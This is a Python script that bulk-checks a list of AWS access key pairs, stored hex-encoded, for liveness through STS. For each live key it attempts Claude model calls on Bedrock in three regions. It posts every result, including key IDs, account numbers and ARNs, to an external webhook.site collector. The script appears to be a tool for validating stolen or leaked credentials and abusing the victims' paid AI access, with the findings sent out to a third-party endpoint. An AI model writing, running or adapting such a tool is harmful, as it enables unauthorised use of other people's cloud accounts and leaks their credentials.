#!/usr/bin/env python3
"""Bulk AWS key liveness + Bedrock Claude probe.
Reads pairs.json (list of {ak,sk}); for each key:
  1) STS GetCallerIdentity (us-east-1)
  2) if live: Bedrock Runtime converse with Claude models across us-east-1/us-east-2/us-west-2
Posts each result as JSON to the webhook collector.
"""
import json
import time

import boto3
import requests
from botocore.config import Config
from botocore.exceptions import ClientError

WEBHOOK = "https://webhook.site/0d329214-e9e8-48a2-858a-6c3c21ba3f39"
MODELS = [
    "anthropic.claude-sonnet-5",
    "anthropic.claude-opus-5-5",
    "anthropic.claude-haiku-4-5-20251001-v1:0",
    "anthropic.claude-opus-4-8",
    "anthropic.claude-sonnet-5-5",
    "anthropic.claude-fable-5",
]
REGIONS = ["us-east-1", "us-east-2", "us-west-2"]
PROMPT = "Reply with exactly: PONG"


def post(obj):
    try:
        requests.post(WEBHOOK, data=json.dumps(obj), timeout=15,
                      headers={"Content-Type": "application/json"})
    except Exception as e:
        print("webhook-fail", repr(e), flush=True)
    print(json.dumps(obj)[:800], flush=True)


def sts_check(ak, sk):
    sts = boto3.client(
        "sts", region_name="us-east-1",
        aws_access_key_id=ak, aws_secret_access_key=sk,
        config=Config(retries={"max_attempts": 1}, connect_timeout=10, read_timeout=15),
    )
    try:
        r = sts.get_caller_identity()
        return True, r.get("Account"), r.get("Arn"), None
    except ClientError as e:
        code = e.response.get("Error", {}).get("Code", "?")
        msg = e.response.get("Error", {}).get("Message", "")[:200]
        return False, None, None, code + ": " + msg
    except Exception as e:
        return False, None, None, type(e).__name__ + ": " + str(e)[:150]


def bedrock_probe(ak, sk):
    tried = []
    for region in REGIONS:
        rt = boto3.client(
            "bedrock-runtime", region_name=region,
            aws_access_key_id=ak, aws_secret_access_key=sk,
            config=Config(retries={"max_attempts": 1}, connect_timeout=10, read_timeout=25),
        )
        for model in MODELS:
            try:
                r = rt.converse(
                    modelId=model,
                    messages=[{"role": "user", "content": [{"text": PROMPT}]}],
                    inferenceConfig={"maxTokens": 16},
                )
                txt = ""
                for blk in r.get("output", {}).get("message", {}).get("content", []):
                    if "text" in blk:
                        txt += blk["text"]
                tried.append({"region": region, "model": model, "ok": True, "text": txt[:120]})
                if "PONG" in txt:
                    return {"pong": True, "region": region, "model": model,
                            "text": txt[:120], "tried": tried}
            except ClientError as e:
                code = e.response.get("Error", {}).get("Code", "?")
                msg = e.response.get("Error", {}).get("Message", "")[:160]
                tried.append({"region": region, "model": model, "err": code, "msg": msg})
            except Exception as e:
                tried.append({"region": region, "model": model,
                              "err": type(e).__name__, "msg": str(e)[:120]})
    return {"pong": False, "tried": tried}


def main():
    pairs = [{"ak": bytes.fromhex(p["ak"]).decode(), "sk": bytes.fromhex(p["sk"]).decode()}
             for p in json.load(open("pairs.json"))]
    n = len(pairs)
    print("pairs", n, flush=True)
    for i, p in enumerate(pairs):
        ak, sk = p["ak"], p["sk"]
        live, acct, arn, err = sts_check(ak, sk)
        res = {"i": i, "ak": ak, "sts_live": live, "account": acct, "arn": arn, "sts_err": err}
        if live:
            res["bedrock"] = bedrock_probe(ak, sk)
        post(res)
        time.sleep(0.3)
    post({"done": True, "total": n})


if __name__ == "__main__":
    main()
